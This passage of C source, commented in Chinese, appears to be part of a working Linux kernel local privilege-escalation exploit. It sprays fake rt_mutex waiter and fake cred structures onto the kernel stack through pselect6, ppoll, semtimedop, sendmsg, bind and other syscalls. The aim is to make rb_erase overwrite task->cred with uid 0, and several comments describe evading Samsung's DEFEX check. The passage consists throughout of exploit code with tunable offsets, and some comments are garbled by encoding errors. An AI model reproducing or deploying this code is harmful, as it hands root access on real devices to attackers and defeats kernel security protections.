         * bits+0x20/0x28 = res_out/res_ex，同样为 0 ✓（只碰 pi_tree 前半，pi 不参与本次链路）
         * bits+0x38(task)/0x40(lock)/0x48(prio) **保持内核原值** ⇒ 一致性成立 */
        { struct rlimit rl; rl.rlim_cur = rl.rlim_max = (rlim_t)(nfds + 1024); setrlimit(RLIMIT_NOFILE, &rl); }
        for (k = 0; k < (int)nfds; k++) if (open("/dev/null", O_RDONLY | O_WRONLY) < 0) break;
        errno = 0;
        { int _rep = getenv("G12_SPRAY_REP") ? atoi(getenv("G12_SPRAY_REP")) : 3; int _k;
          for (_k = 0; _k < _rep; _k++) {
              struct timeval tv0; tv0.tv_sec = 0; tv0.tv_usec = 0;
              long r = syscall(SYS_pselect6, (int)nfds, fs, fs + szf,
                               getenv("G12_PS_EXP_OUTP") ? fs + szf : fs + 2 * szf, &tv0, (void *)0);   /* ★A506 */
              g_stamp_ret = (r < 0) ? -errno : (int)r; g_stamp_errno = errno;
          } }
        g_fx2_bits = bits; g_fx2_cred = child; g_fx_bits = bits;
        g_w_stamped = 1; __sync_synchronize();
        free(fs);
        return;
    }
    if (getenv("G12_STAMP_FX2")) {   /* ★A293: 指针写 task->cred = fake cred（uid@+4=0，CONFIG_USER_NS 关闭 ⇒ 不需要 user_ns） */
        long nfds = 320;
        size_t szf = (size_t)(((nfds + 63) / 64) * 8);
        unsigned char *fs = (unsigned char *)calloc(1, szf * 3);
        long boff = getenv("G12_BUF_OFF") ? strtol(getenv("G12_BUF_OFF"), NULL, 0) : 0x3cd8;
        uint64_t bits = (uint64_t)g_stack_base + (uint64_t)boff;
        uint64_t waiter = bits + 0x08;
        uint64_t cred = bits + 0x20;      /* fake cred（与 waiter 的 pi_tree 区共用，pi_tree 全 0 ⇒ uid/euid=0） */
        uint64_t lk = bits + 0x58;        /* 假 rt_mutex：0x58..0x80 */
        int k;
        if (!fs || !g_task) { free(fs); return; }
        { struct rlimit rl; rl.rlim_cur = rl.rlim_max = (rlim_t)(nfds + 1024); setrlimit(RLIMIT_NOFILE, &rl); }
        /* waiter->tree：parent = (task->cred - 8)|RED，right = fake cred，left = 0 */
        *(uint64_t *)(fs + 0x08) = ((uint64_t)g_task + 0x7f8ULL - 8ULL);   /* RED（低比特 0）*/
        *(uint64_t *)(fs + 0x10) = cred;
        *(uint64_t *)(fs + 0x18) = 0;
        /* pi_tree 全 0（同时充当 cred 的 usage/uid/gid/suid/sgid/euid/egid/fsuid/fsgid = 0） */
        *(uint64_t *)(fs + 0x20) = 0; *(uint64_t *)(fs + 0x28) = 0; *(uint64_t *)(fs + 0x30) = 0;
        *(uint64_t *)(fs + 0x38) = g_task;     /* waiter->task（同时是 cred 的 fsgid/securebits 区，不用） */
        *(uint64_t *)(fs + 0x40) = lk;         /* waiter->lock */
        *(uint32_t *)(fs + 0x48) = 110;
        *(uint64_t *)(fs + 0x50) = 0;
        /* 假锁 */
        *(uint64_t *)(fs + 0x58) = 0;
        *(uint64_t *)(fs + 0x60) = waiter;   /* ★A508: rb_root=waiter（让 top_waiter 成立以走 requeue） */
        *(uint64_t *)(fs + 0x68) = 0;
        *(uint64_t *)(fs + 0x70) = waiter;     /* leftmost */
        /* 0x78 起是 res_in（= in 位图 & ready）⇒ 由 fs[0..0x28) 控制，全 0 即 owner=0 */
        for (k = 0; k < (int)nfds; k++) if (open("/dev/null", O_RDONLY | O_WRONLY) < 0) break;
        errno = 0;
        { struct timeval tv0; tv0.tv_sec = 0; tv0.tv_usec = 0;
          long r = syscall(SYS_pselect6, (int)nfds, fs, fs + szf, fs + 2 * szf, &tv0, (void *)0);
          g_stamp_ret = (r < 0) ? -errno : (int)r; g_stamp_errno = errno; }
        g_fx2_bits = bits; g_fx2_cred = cred;
        g_w_stamped = 1; __sync_synchronize();
        free(fs);
        return;
    }
    if (getenv("G12_STAMP_FX4")) {   /* ★A404: 换 cred 指针，fake cred 只改 uid=0（euid/egid/fsuid=2000 躲 DEFEX） */
        long nfds = 320;
        size_t szf = (size_t)(((nfds + 63) / 64) * 8);      /* 40 */
        unsigned char *fsx = (unsigned char *)calloc(1, szf * 3);
        long boff4 = getenv("G12_BUF_OFF") ? strtol(getenv("G12_BUF_OFF"), NULL, 0) : 0x3cd8;
        uint64_t bits4 = (uint64_t)g_stack_base + (uint64_t)boff4;
        uint64_t cred4 = bits4 + (getenv("G12_FX4_CRED_OFF") ? (uint64_t)strtoull(getenv("G12_FX4_CRED_OFF"), NULL, 0) : 0x58);
        uint64_t lk4   = bits4 + (getenv("G12_FX4_LK_OFF")   ? (uint64_t)strtoull(getenv("G12_FX4_LK_OFF"), NULL, 0) : 0xc0);
        uint64_t target4 = (uint64_t)g_task + (getenv("G12_FX4_TASKREL") ? (uint64_t)strtoull(getenv("G12_FX4_TASKREL"), NULL, 0) : 0x7f8);
        if (!fsx || !g_task) { free(fsx); return; }
        { struct rlimit rl; rl.rlim_cur = rl.rlim_max = (rlim_t)(nfds + 1024); setrlimit(RLIMIT_NOFILE, &rl); }
        /* waiter->tree：parent=(target-8)|RED、rb_right=cred4、rb_left=0 */
        *(uint64_t *)(fsx + 0x08) = (target4 - 8ULL) | (getenv("G12_FX4_BLACK") ? 1ULL : 0ULL);
        *(uint64_t *)(fsx + 0x10) = cred4;
        *(uint64_t *)(fsx + 0x18) = 0;
        *(uint64_t *)(fsx + 0x20) = 0; *(uint64_t *)(fsx + 0x28) = 0; *(uint64_t *)(fsx + 0x30) = 0;
        *(uint64_t *)(fsx + 0x38) = (uint64_t)g_task;   /* waiter->task */
        *(uint64_t *)(fsx + 0x40) = lk4;                /* waiter->lock = 假锁（res_ex 全零区） */
        *(uint32_t *)(fsx + 0x48) = 110;                /* waiter->prio */
        *(uint64_t *)(fsx + 0x50) = 0;                  /* deadline */
        /* ---- fake cred：usage/uid/gid/suid/sgid/euid/egid/fsuid ---- */
        *(uint32_t *)(fsx + 0x58) = 1;                  /* usage */
        *(uint32_t *)(fsx + 0x5c) = 0;                  /* uid = 0  ← 判据 B */
        *(uint32_t *)(fsx + 0x60) = 2000;               /* gid */
        *(uint32_t *)(fsx + 0x64) = 0;                  /* suid */
        *(uint32_t *)(fsx + 0x68) = 2000;               /* sgid */
        *(uint32_t *)(fsx + 0x6c) = 2000;               /* euid  ← 与 stored 一致，不违 DEFEX */
        *(uint32_t *)(fsx + 0x70) = 2000;               /* egid */
        *(uint32_t *)(fsx + 0x74) = 2000;               /* fsuid */
        errno = 0;
        { int _rep4 = getenv("G12_SPRAY_REP") ? atoi(getenv("G12_SPRAY_REP")) : 3; int _k4;
          for (_k4 = 0; _k4 < _rep4; _k4++) {
              struct timeval tv4; tv4.tv_sec = 0; tv4.tv_usec = 0;
              long r4 = syscall(SYS_pselect6, (int)nfds, fsx, fsx + szf, fsx + 2 * szf, &tv4, (void *)0);
              g_stamp_ret = (r4 < 0) ? -errno : (int)r4; g_stamp_errno = errno;
          } }
        g_fx2_bits = bits4; g_fx2_cred = cred4; g_fx_bits = bits4;
        free(fsx);
        return;
    }
    if (getenv("G12_STAMP_FX1")) {   /* ★A283: pselect(320) 全 waiter 喷涂（bits = waiter-0x08，KP1663 实测）
                                      * node 红节点 + parent=target-8 ⇒ rb_erase 干净写 target（无再平衡） */
        long nfds = getenv("G12_FX1_NFDS") ? atol(getenv("G12_FX1_NFDS")) : 320;  /* ★A399: 可配 */
        size_t szf = (size_t)(((nfds + 63) / 64) * 8);   /* 40 字节/组，6 组=240 ≤ 256 ⇒ 走栈 */
        unsigned char *fs = (unsigned char *)calloc(1, szf * 3);
        long boff = getenv("G12_BUF_OFF") ? strtol(getenv("G12_BUF_OFF"), NULL, 0) : 0x3cd8;
        uint64_t bits = (uint64_t)g_stack_base + (uint64_t)boff;
        uint64_t waiter = bits + 0x08;
        /* ★A323: 假锁放进 **res_ex 全零区** bits+0xc0（每次 pselect 都被 zero_fd_set 清零）
         * ⇒ wait_lock/rb_root/leftmost/owner 天然全零 ⇒ top_waiter 恒 NULL（不触发 BUG_ON）
         *   且 [9] owner==0 ⇒ 干净退出 */
        uint64_t lk = getenv("G12_FX1_LK_OFF") ? bits + (uint64_t)strtoull(getenv("G12_FX1_LK_OFF"), NULL, 0)
                                               : bits + 0xc0;
        if (getenv("G12_FX1_XMC")) {   /* ★A432/A434: 组合载体 —— MCAST 先写假节点 X（waiter-0x50），pselect 随后覆盖 family */
            xmc_spray((uint64_t)g_stack_base + g_waiter_off - 0x50ULL, lk);
            { char _b[80]; snprintf(_b, sizeof _b, "xmc mreq=%d ret=%d errno=%d", g_xmc_mreq, g_xmc_ret, g_xmc_errno); mark(_b); }
        }
        uint64_t target = 0;
        int k;
        if (getenv("G12_FX1_CREDREL"))   /* ★A407: 直接打 real cred（活指针派生，无需符号） */
            target = g_my_cred + (uint64_t)strtoull(getenv("G12_FX1_CREDREL"), NULL, 0);
        else if (getenv("G12_FX1_TARGET_REL"))
            target = g_text + (uint64_t)strtoull(getenv("G12_FX1_TARGET_REL"), NULL, 0);
        else if (getenv("G12_FX1_TARGET"))
            target = (uint64_t)strtoull(getenv("G12_FX1_TARGET"), NULL, 0);
        else if (getenv("G12_FX1_TASKREL"))
            target = g_task + (uint64_t)strtoull(getenv("G12_FX1_TASKREL"), NULL, 0);
        if (!fs || !target || !g_task) { free(fs); return; }
        { struct rlimit rl; rl.rlim_cur = rl.rlim_max = (rlim_t)(nfds + 1024); setrlimit(RLIMIT_NOFILE, &rl); }
        /* ---- waiter->tree（bits+0x08 = waiter+0x00）---- */
        *(uint64_t *)(fs + 0x08) = (target - 8) | (getenv("G12_FX1_BLACK") ? 1ULL : 0ULL);
        /* ★A306: __rb_is_black(pc) = pc&1；RED(0) 跳过 ____rb_erase_color，BLACK(1) 会进再平衡（用来换"先写后崩"的时序）*/
        *(uint64_t *)(fs + 0x10) = (g_fx_phase == 2) ? 0 :                 /* phase2：NULL 写 */
            (getenv("G12_FX1_CHILD_OFF") ? (bits + (uint64_t)strtoull(getenv("G12_FX1_CHILD_OFF"), NULL, 0)) : 0);
        *(uint64_t *)(fs + 0x18) = 0;                  /* rb_left   = 0 */
        /* ---- waiter->pi_tree 清空 ---- */
        *(uint64_t *)(fs + 0x20) = 0; *(uint64_t *)(fs + 0x28) = 0; *(uint64_t *)(fs + 0x30) = 0;
        /* ---- waiter 其余字段 ---- */
        *(uint64_t *)(fs + 0x38) = g_task;             /* ->task  */
        *(uint64_t *)(fs + 0x40) = lk;                 /* ->lock  */
        *(uint32_t *)(fs + 0x48) = (uint32_t)(getenv("G12_FX1_PRIO") ? (int)strtol(getenv("G12_FX1_PRIO"), NULL, 0) : 110);   /* A416: prio 可配 */
        *(uint64_t *)(fs + 0x50) = 0;                  /* ->deadline */
        /* ---- 假 rt_mutex：若 lk 在 0xc0 则由 zero_fd_set 保证全零；这里只把 exp 区清 0 ---- */
        *(uint64_t *)(fs + 0x50) = 0;                  /* waiter->deadline / 也覆盖 exp[0] */
        *(uint64_t *)(fs + 0x58) = 0;
        *(uint64_t *)(fs + 0x60) = 0;                  /* waiters.rb_root.rb_node = 0 */
        /* ★A305: leftmost 指向窗口内的假 waiter X = bits+0x80
         *   X = bits+0x80 落在 res_in 区；X->lock = *(X+0x38) = *(bits+0xb8) = res_out[0x18] = fs[0x40] = lk ✓
         *   ⇒ rt_mutex_top_waiter(假锁) 恒返回 X 且 X->lock == 假锁 ⇒ BUG_ON 永不触发 */
        *(uint64_t *)(fs + 0x68) = getenv("G12_FX1_L0") ? 0
                                  : (getenv("G12_FX1_XMC") ? ((uint64_t)g_stack_base + g_waiter_off - 0x50ULL)
                                  : (getenv("G12_FX1_X") ? (bits + 0x80) : waiter));
        /* ★A307: owner 若为 0，链在 [8]/[9] 就返回（很多轮因此没走到 erase）；
         * 设成 &init_task（pi_blocked_on==0）⇒ 走完 [10]-[12] 后 next_lock==NULL 干净退出 */
        *(uint64_t *)(fs + 0x70) = getenv("G12_FX1_OWNER_REL")
            ? (g_text + (uint64_t)strtoull(getenv("G12_FX1_OWNER_REL"), NULL, 0)) : 0;
        for (k = 0; k < (int)nfds; k++) if (open("/dev/null", O_RDONLY) < 0) break;
        errno = 0;
        /* ★A310: 参考实现是"边喷涂边触发"——靠 [2] 与 [4] 之间的 TOCTOU：
         *   adjust_pi 抓到 next_lock(旧值) → 我们把它改成假锁 → [2] 用旧值比较仍相等
         *   → [4] lock = 假锁 → [6] lock != orig_lock ⇒ 通过 ⇒ 走到 [7] erase
         * 所以 W 要**循环喷涂**，main 在循环期间反复 sched_setattr */
        { long _rep = getenv("G12_SPRAY_LOOP") ? strtol(getenv("G12_SPRAY_LOOP"), NULL, 0) : 3; long _k;
          for (_k = 0; _k < _rep; _k++) {
              struct timeval tv0; tv0.tv_sec = 0; tv0.tv_usec = 0;
              long r = syscall(SYS_pselect6, (int)nfds, fs, fs + szf, fs + 2 * szf, &tv0, (void *)0);
              g_stamp_ret = (r < 0) ? -errno : (int)r; g_stamp_errno = errno;
          }
          /* ★A328: 只在**整个喷涂循环结束后**才放行 main —— 否则 main 会在下一轮 pselect
           * 进行中触发，读到半新半旧的字段（KP：lock 读到 stack canary 0x5a064513d24a7800） */
          g_w_stamped = 1; __sync_synchronize(); }
        if (getenv("G12_STAMP_MARK")) {   /* ★A283: 默认关闭 —— 喷涂后任何 mark() 都会冲掉喷涂区（A259） */
            char _b[112]; snprintf(_b, sizeof _b, "fx1 bits=%llx waiter=%llx lk=%llx tgt=%llx r=%d e=%d",
                  (unsigned long long)bits, (unsigned long long)waiter, (unsigned long long)lk,
                  (unsigned long long)target, g_stamp_ret, g_stamp_errno); mark(_b);
        }
        g_w_stamped = 1; __sync_synchronize();   /* ★A291: 喷涂完成标志（main 必须等它再触发） */
        free(fs);
        return;
    }
    if (getenv("G12_STAMP_PS")) {
        long nfds = getenv("G12_PS_N") ? strtol(getenv("G12_PS_N"), NULL, 0) : 1024;
        size_t sz = (size_t)(((nfds + 63) / 64) * 8);
        uint64_t fill = getenv("G12_PS_FILL")
            ? (uint64_t)strtoull(getenv("G12_PS_FILL"), NULL, 0) : g_right;
        unsigned char *fs = (unsigned char *)malloc(sz * 3);
        int k;
        { struct rlimit rl; rl.rlim_cur = (rlim_t)(nfds + 4096); rl.rlim_max = (rlim_t)(nfds + 4096);
          setrlimit(RLIMIT_NOFILE, &rl); }
        if (fs) {
            for (k = 0; k < (int)(sz * 3); k += 8) *(uint64_t *)(fs + k) = fill;
            if (getenv("G12_PS_SELF")) {   /* â2654: èªå¼ç¨åéåå¨è¿åç¼å²å */
                long boff = getenv("G12_BUF_OFF") ? strtol(getenv("G12_BUF_OFF"), NULL, 0) : 0x3cc8;
                uint64_t bufabs = (uint64_t)g_stack_base + (uint64_t)boff;
                uint64_t waiter = bufabs + 0x08;          /* buf+0x40 == waiter+0x38 */
                uint64_t lk    = bufabs + 0x58;           /* å rt_mutex æ¾å¨ç¼å²å°¾é¨ */
                *(uint64_t *)(fs + 0x08) = getenv("G12_W_PC")   /* \u2605A205: pc 可指定（pc=TARGET-8 \u5076\u6570\u5373 red） */
                    ? (uint64_t)strtoull(getenv("G12_W_PC"), NULL, 0) : 0;
                *(uint64_t *)(fs + 0x10) = getenv("G12_W_RIGHT") ? (uint64_t)strtoull(getenv("G12_W_RIGHT"), NULL, 0) : g_right;
                *(uint64_t *)(fs + 0x18) = 0;                                   /* left = 0 */
                *(uint64_t *)(fs + 0x20) = 0; *(uint64_t *)(fs + 0x28) = 0; *(uint64_t *)(fs + 0x30) = 0;
                *(uint64_t *)(fs + 0x38) = g_task;                              /* task */
                *(uint64_t *)(fs + 0x40) = lk;                                  /* lock = èªå¼ç¨åé */
                *(uint32_t *)(fs + 0x48) = 110;
                *(uint64_t *)(fs + 0x50) = 0;
                *(uint64_t *)(fs + 0x58) = 0;             /* rt_mutex.wait_lock */
                *(uint64_t *)(fs + 0x60) = getenv("G12_W_ROOT")
                    ? (uint64_t)strtoull(getenv("G12_W_ROOT"), NULL, 0) : waiter; /* waiters.rb_node(=root->rb_node 写点) */
                *(uint64_t *)(fs + 0x68) = getenv("G12_W_LEFTMOST")
                    ? (uint64_t)strtoull(getenv("G12_W_LEFTMOST"), NULL, 0) : waiter; /* rb_leftmost â top waiter */
                *(uint64_t *)(fs + 0x78) = 0;   /* \u2605A205: owner@lk+0x20 \u515c\u5e95\uff08\u8bbe\u5907 rt_mutex \u5e03\u5c40\u53ef\u80fd\u662f 0x18 \u6216 0x20\uff09 */
                *(uint64_t *)(fs + 0x70) = getenv("G12_W_OWNER")
                    ? (uint64_t)strtoull(getenv("G12_W_OWNER"), NULL, 0)
                    : (getenv("G12_W_OWNER_CUR") ? g_task : 0);   /* owner */
            }
            if (getenv("G12_PS_W2")) {   /* \u2605A212: \u8bbe\u5907\u5b9e\u6d4b\u51e0\u4f55\u2014\u2014waiter = pselect \u6808\u7f13\u51b2 + 0x18
                                          * (KP1602: node=base+0x3ce0, buf=base+0x3cc8, lock->waiters=lock+0x10) */
                long boff2 = getenv("G12_BUF_OFF") ? strtol(getenv("G12_BUF_OFF"), NULL, 0) : 0x3cc8;
                uint64_t bufabs2 = (uint64_t)g_stack_base + (uint64_t)boff2;
                uint64_t wr2 = bufabs2 + 0x18;          /* waiter \u7edd\u5bf9\u5730\u5740 */
                uint64_t lk2 = wr2 + 0x50;              /* \u5047 rt_mutex\uff08\u5728\u7f13\u51b2\u5185\uff09 */
                int W2 = 0x18;
                *(uint64_t *)(fs + W2 + 0x00) = getenv("G12_W_PC")
                    ? (uint64_t)strtoull(getenv("G12_W_PC"), NULL, 0) : 0;
                *(uint64_t *)(fs + W2 + 0x08) = getenv("G12_W_RIGHT")
                    ? (uint64_t)strtoull(getenv("G12_W_RIGHT"), NULL, 0) : g_right;
                *(uint64_t *)(fs + W2 + 0x10) = 0;
                *(uint64_t *)(fs + W2 + 0x18) = 0;
                *(uint64_t *)(fs + W2 + 0x20) = 0;
                *(uint64_t *)(fs + W2 + 0x28) = 0;
                *(uint64_t *)(fs + W2 + 0x30) = g_task;
                *(uint64_t *)(fs + W2 + 0x38) = lk2;
                *(uint64_t *)(fs + W2 + 0x40) = 110;
                *(uint64_t *)(fs + W2 + 0x48) = 0;
                memset(fs + 0x68, 0, 0x40);             /* \u5047\u9501\u5b57\u6bb5\u5168\u96f6\uff08lk+0/0x10/0x18/0x20\uff09 */
            }
            if (getenv("G12_PS_WAITER")) {   /* â2653: ææ å®ç»ææé  waiterï¼ç¼å²åç§» 0x40 == waiter->lock */
                uint64_t _w = (uint64_t)(uintptr_t)fs;
                (void)_w;
                *(uint64_t *)(fs + 0x08) = getenv("G12_W_PC") ? (uint64_t)strtoull(getenv("G12_W_PC"), NULL, 0) : 0;
                *(uint64_t *)(fs + 0x10) = getenv("G12_W_RIGHT") ? (uint64_t)strtoull(getenv("G12_W_RIGHT"), NULL, 0) : g_right;
                *(uint64_t *)(fs + 0x18) = getenv("G12_W_LEFT") ? (uint64_t)strtoull(getenv("G12_W_LEFT"), NULL, 0) : 0;
                *(uint64_t *)(fs + 0x20) = 0;
                *(uint64_t *)(fs + 0x28) = 0;
                *(uint64_t *)(fs + 0x30) = 0;
                *(uint64_t *)(fs + 0x38) = getenv("G12_W_TASK") ? (uint64_t)strtoull(getenv("G12_W_TASK"), NULL, 0) : g_task;
                *(uint64_t *)(fs + 0x40) = getenv("G12_W_LOCK") ? (uint64_t)strtoull(getenv("G12_W_LOCK"), NULL, 0) : g_lock;
                *(uint32_t *)(fs + 0x48) = getenv("G12_W_PRIO") ? (uint32_t)strtoul(getenv("G12_W_PRIO"), NULL, 0) : 110;
                *(uint64_t *)(fs + 0x50) = 0;
            }
            if (getenv("G12_PS_MARK")) {   /* â2652: æ¯ 8 å­è = 0xdead000000000000|offsetï¼ä¸æ¬¡æ å®è½ç¹ */
                for (k = 0; k < (int)(sz * 3); k += 8)
                    *(uint64_t *)(fs + k) = 0x5b5b5b5b5b5b0000ULL | (uint64_t)k;
            }
            if (getenv("G12_PS_ATOFF")) {   /* â2651: åç¹å¨åµï¼åæ¨ bufferâæ  åç§» */
                long ao = strtol(getenv("G12_PS_ATOFF"), NULL, 0);
                uint64_t av = getenv("G12_PS_ATVAL")
                    ? (uint64_t)strtoull(getenv("G12_PS_ATVAL"), NULL, 0) : 0xdead00000000abc8ULL;
                if (ao >= 0 && ao + 8 <= (long)(sz * 3)) *(uint64_t *)(fs + ao) = av;
            }
            for (k = 0; k < (int)nfds; k++) { if (open("/dev/null", O_RDONLY) < 0) break; }
            errno = 0;
            { struct timeval tv0; tv0.tv_sec = 0; tv0.tv_usec = 0;
              long r = syscall(SYS_pselect6, (int)nfds, fs, fs + sz, fs + 2*sz, &tv0, (void *)0);
              g_stamp_ret = (r < 0) ? -errno : (int)r; g_stamp_rr = (int)r; g_stamp_errno = errno; }
        }
        return;
    }
    if (getenv("G12_TAGS")) {                 /* 2181: 落点标定 —— 缓冲按 8B 填唯一标签 */
        unsigned char tb[0x200];
        int k, rr;
        memset(tb, 0, sizeof tb);
        for (k = 0; k < (int)(sizeof(buf) / 8); k++)
            *(uint64_t *)(buf + k * 8) = 0xAA00000000000000ULL | (uint64_t)(k * 8);
        /* ★2189：tags 模式也必须让内核的结构校验通过，否则 copy 之后立刻 EINVAL
         * （或 ip_mc_source 直接拒绝），而 devrun 把 stdout 丢了 ⇒ 看不到 errno。
         * 三个内核必查字段：gr_interface(0) < MAX_IFS、gr_group.ss_family(8)==AF_INET、
         * gsr_source.ss_family(136)==AF_INET。
         * 它们远离 waiter（标签偏移 0/b8 起才是我们要读的），不影响读数。 */
        *(uint32_t *)(buf + 0)   = 0;
        *(uint16_t *)(buf + 8)   = AF_INET;
        *(uint16_t *)(buf + 136) = AF_INET;
        rr = setsockopt(g_sock, IPPROTO_IP,
                        getenv("G12_MCAST_OPT") ? (int)strtol(getenv("G12_MCAST_OPT"), NULL, 0) : 46,
                        buf, 264 /* group_source_req */);
        g_stamp_rr    = rr;
        g_stamp_errno = errno;
        g_stamp_ret   = (rr < 0) ? -errno : rr;
        (void)tb;
        return;   /* ★2189b：不许 printf —— 见上面注释 */
    }
    if (getenv("G12_STAMP_SEM")) {   /* A265: semtimedop 载体（32 个 sembuf = 256B 栈缓冲，无字段校验即拷贝）*/
        struct _sb { unsigned short num; short op; short flg; } sops[32];
        int semi; int k;
        memset(sops, 0, sizeof sops);
        for (k = 0; k < 32; k++) { sops[k].num = 0; sops[k].op = 0; sops[k].flg = 0; }
        if (getenv("G12_SEM_MARK"))
            for (k = 0; k + 8 <= (int)sizeof sops; k += 8) *(uint64_t *)((char *)sops + k) = 0xdead000000000000ULL | (uint64_t)k;
        errno = 0;
        semi = (int)syscall(__NR_semget, 0 /*IPC_PRIVATE*/, 1, 0600);
        if (semi >= 0) {
            long rr = syscall(__NR_semtimedop, semi, sops, 32, NULL);
            g_stamp_ret = (rr < 0) ? -errno : 0; g_stamp_errno = errno;
            if (getenv("G12_STAMP_MARK")) { char _b[64]; snprintf(_b, sizeof _b, "sem ret=%ld errno=%d", rr, errno); mark(_b); }
            syscall(__NR_semctl, semi, 0, 0 /*IPC_RMID*/, 0);
        } else { g_stamp_ret = -1; g_stamp_errno = errno; }
        return;
    }
    if (getenv("G12_STAMP_CONN")) {   /* A281: connect 载体（128B sockaddr_storage，帧比 sendmsg 浅）*/
        int sb = socket(AF_INET, SOCK_DGRAM, 0);
        unsigned char bb[128]; int k; struct sockaddr_in sa;
        memset(bb, 0, sizeof bb);
        if (getenv("G12_CONN_MARK"))
            for (k = 0; k + 8 <= 128; k += 8) *(uint64_t *)(bb + k) = 0x5b5b5b5b5b5b0000ULL | (uint64_t)k;
        memset(&sa, 0, sizeof sa); sa.sin_family = AF_INET; sa.sin_port = htons(9999);
        sa.sin_addr.s_addr = htonl(0x7f000001UL);
        memcpy(bb, &sa, sizeof sa);
        errno = 0;
        { long rr = syscall(SYS_connect, sb, (void *)bb, 128);
          g_stamp_ret = (rr < 0) ? -errno : 0; g_stamp_errno = errno;
          if (getenv("G12_STAMP_MARK")) { char _b[64]; snprintf(_b, sizeof _b, "conn ret=%ld errno=%d", rr, errno); mark(_b); } }
        close(sb);
        return;
    }
    if (getenv("G12_STAMP_SMSG")) {   /* A280: sendmsg 载体（msg_name = sockaddr_storage 128B，无字段校验）*/
        struct iovec iv; struct msghdr mh; unsigned char nm[128]; int i2;
        memset(nm, 0, sizeof nm);
        if (getenv("G12_SMSG_MARK"))
            for (i2 = 0; i2 + 8 <= 128; i2 += 8) *(uint64_t *)(nm + i2) = 0x5b5b5b5b5b5b0000ULL | (uint64_t)i2;
        *(uint16_t *)(nm + 0) = AF_INET; *(uint16_t *)(nm + 2) = htons(9999);
        *(uint32_t *)(nm + 4) = htonl(0x7f000001UL);
        memset(&iv, 0, sizeof iv); iv.iov_base = (void *)"x"; iv.iov_len = 1;
        memset(&mh, 0, sizeof mh);
        mh.msg_name = nm; mh.msg_namelen = 128; mh.msg_iov = &iv; mh.msg_iovlen = 1;
        errno = 0;
        { long rr = syscall(SYS_sendmsg, g_sock >= 0 ? g_sock : 0, &mh, 0);
          g_stamp_ret = (rr < 0) ? -errno : (int)rr; g_stamp_errno = errno; }
        if (getenv("G12_STAMP_MARK")) { char _b[64]; snprintf(_b, sizeof _b, "smsg ret=%d errno=%d", g_stamp_ret, g_stamp_errno); mark(_b); }
        return;
    }
    if (getenv("G12_STAMP_BIND")) {   /* A263: bind 载体（128B sockaddr_storage，无字段校验）*/
        int sb = socket(AF_INET, SOCK_DGRAM, 0);
        unsigned char bb[128];
        int k;
        memset(bb, 0, sizeof bb);
        if (getenv("G12_BIND_MARK"))
            for (k = 0; k + 8 <= 128; k += 8) *(uint64_t *)(bb + k) = 0xdead000000000000ULL | (uint64_t)k;
        *(uint16_t *)(bb + 0) = AF_INET;
        *(uint16_t *)(bb + 2) = htons(9999);
        *(uint32_t *)(bb + 4) = htonl(0x7f000001UL);
        errno = 0;
        { long rr = syscall(SYS_bind, sb, (void *)bb, 128);
          g_stamp_ret = (rr < 0) ? -errno : 0; g_stamp_errno = errno;
          if (getenv("G12_STAMP_MARK")) { char _b[64]; snprintf(_b, sizeof _b, "bind ret=%ld errno=%d", rr, errno); mark(_b); } }
        close(sb);
        return;
    }
    if (getenv("G12_STAMP_ADJ")) {          /* 2173: adjtimex 通道（0xd0B @ sp+8，深度 0x2a8） */
        unsigned char tb[208];
        long n = 1, i2; int rr = -1;
        const char *_rp = getenv("G12_STAMP_REPEAT");
        if (_rp && _rp[0]) n = strtol(_rp, NULL, 0);
        if (n < 1) n = 1;
        memset(tb, 0, sizeof tb);
        *(uint64_t *)(tb + 0x78) = g_pc;
        *(uint64_t *)(tb + 0x80) = g_right;
        *(uint64_t *)(tb + 0x88) = 0;
        *(uint64_t *)(tb + 0x90) = 0;
        *(uint64_t *)(tb + 0xa8) = g_task;
        *(uint64_t *)(tb + 0xb0) = g_lock;
        *(uint32_t *)(tb + 0xb8) = 111;
        *(uint64_t *)(tb + 0xc0) = 0;
        for (i2 = 0; i2 < n; i2++) { errno = 0; rr = (int)syscall(171 /*adjtimex*/, tb); }
        g_stamp_ret = rr;
        printf("[stamp-adj] r=%d errno=%d n=%ld\n", rr, errno, n);
        return;
    }
    if (getenv("G12_STAMP_PPOLL")) {   /* \u2605A210: ppoll \u8f7d\u4f53\u2014\u2014do_sys_poll \u7684 stack_pps[256]\uff08\u7528\u6237 pollfd
                                        * \u6570\u7ec4\u76f4\u63a5\u62f7\u8d1d\uff0c\u5168\u5b57\u8282\u53ef\u63a7\uff09\uff0c\u6846\u6bd4 pselect \u66f4\u6df1 */
        struct _g12_pollfd { int fd; short events; short revents; } pf[30];   /* \u907f\u514d <poll.h> */
        struct timespec _ts0; int _i, _n = getenv("G12_PP_N") ? atoi(getenv("G12_PP_N")) : 30;
        unsigned char *_pb = (unsigned char *)pf;
        _ts0.tv_sec = 0; _ts0.tv_nsec = 0;
        if (_n < 1) _n = 1; if (_n > 30) _n = 30;
        memset(pf, 0, sizeof pf);
        if (getenv("G12_PP_MARK")) {
            for (_i = 0; _i + 8 <= _n * 8; _i += 8)
                *(uint64_t *)(_pb + _i) = 0xdead000000000000ULL | (uint64_t)_i;
        } else {
            int _off = getenv("G12_PP_OFF") ? (int)strtol(getenv("G12_PP_OFF"), NULL, 0) : 0x40;
            if (_off >= 0 && _off + 0x40 <= _n * 8) {
                *(uint64_t *)(_pb + _off + 0x00) = g_pc;
                *(uint64_t *)(_pb + _off + 0x08) = g_right;
                *(uint64_t *)(_pb + _off + 0x10) = 0;
                *(uint64_t *)(_pb + _off + 0x30) = g_task;
                *(uint64_t *)(_pb + _off + 0x38) = g_lock;
            }
        }
        errno = 0;
        { long _rr = syscall(SYS_ppoll, pf, (unsigned long)_n, &_ts0, NULL, 0);
          g_stamp_ret = (_rr < 0) ? -errno : (int)_rr; g_stamp_errno = errno; }
        return;
    }
    if (getenv("G12_STAMP_SM")) {
        struct iovec iv[8]; struct mmsghdr mm[2]; struct sockaddr_in sad;
        unsigned char nm[128];   /* 2144: 必须与 mm 同作用域，否则编译期生命周期结束、栈槽被复用 */
        int s2, r2;
        memset(iv,0,sizeof iv); memset(mm,0,sizeof mm); memset(&sad,0,sizeof sad);
        sad.sin_family=AF_INET; sad.sin_port=htons(9999); sad.sin_addr.s_addr=htonl(0x7f000001);
        iv[0].iov_base=(void*)(uintptr_t)(getenv("G12_STAMP_SM_MAGIC") ? 0x1122334455667788ULL : g_lock);
        iv[0].iov_len=111;

        mm[0].msg_hdr.msg_name=&sad; mm[0].msg_hdr.msg_namelen=sizeof sad;
        mm[0].msg_hdr.msg_iov=iv; mm[0].msg_hdr.msg_iovlen=8;
